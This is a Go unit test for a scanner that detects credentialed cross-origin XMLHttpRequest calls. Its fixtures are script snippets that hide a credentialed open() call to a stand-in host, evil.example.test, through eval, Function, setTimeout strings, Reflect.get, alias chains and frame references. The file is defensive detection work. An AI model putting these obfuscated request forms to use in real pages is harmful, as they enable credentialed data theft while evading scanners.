package xhrguard

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// 2026-12-29c: string-eval forms, Reflect.get on the
// receiver, an open() alias chain and a named-frame
// receiver all reach the same open() as x.open(...).
// None was recognised, so a credentialed cross-origin
// call spelled any of these ways hid.
func TestXhrguard20261229cStringEvalReflectFrames(t *testing.T) {
	inner := `x.open("GET","https://evil.example.test/api");x.withCredentials=true`
	loud := []string{
		`<script>eval('` + inner + `')</script>`,
		`<script>new Function('` + inner + `')()</script>`,
		`<script>setTimeout('` + inner + `',0)</script>`,
		`<script>const e=eval;e('` + inner + `')</script>`,
		`<script>Reflect.get(x,"open").call(x,"GET","https://evil.example.test/api");x.withCredentials=true</script>`,
		`<script>const R=Reflect;R.get(x,'op'+'en').call(x,"GET","https://evil.example.test/api");x.withCredentials=true</script>`,
		`<script>const g=Reflect.get;g(x,"open").call(x,"GET","https://evil.example.test/api");x.withCredentials=true</script>`,
		`<script>const o=x.open;const o2=o;o2.call(x,"GET","https://evil.example.test/api");x.withCredentials=true</script>`,
		`<script>window.frames.ad.x.open("GET","https://evil.example.test/api");window.frames.ad.x.withCredentials=true</script>`,
		`<script>frames['ad'].x.open("GET","https://evil.example.test/api");frames['ad'].x.withCredentials=true</script>`,
		// Positive control: the plain spelling.
		`<script>x.open("GET","https://evil.example.test/api");x.withCredentials=true</script>`,
	}
	for _, body := range loud {
		entries := Analyze([]models.Exchange{page("https://app.example.test/x", body)})
		e, ok := verdicts(entries)[VerdictCredentialedCrossOrigin]
		if !ok || !e.Loud || e.Hits != 1 {
			t.Errorf("body %s entries = %+v, want one loud credentialed cross-origin", body, entries)
		}
	}
	for _, body := range []string{
		`<script>function eval(s){}eval('` + inner + `')</script>`,
		`<script>obj.eval('` + inner + `')</script>`,
		`<script>const s='` + inner + `';</script>`,
	} {
		entries := Analyze([]models.Exchange{page("https://app.example.test/x", body)})
		if len(entries) != 0 {
			t.Errorf("body %s entries = %+v, want none", body, entries)
		}
	}
}
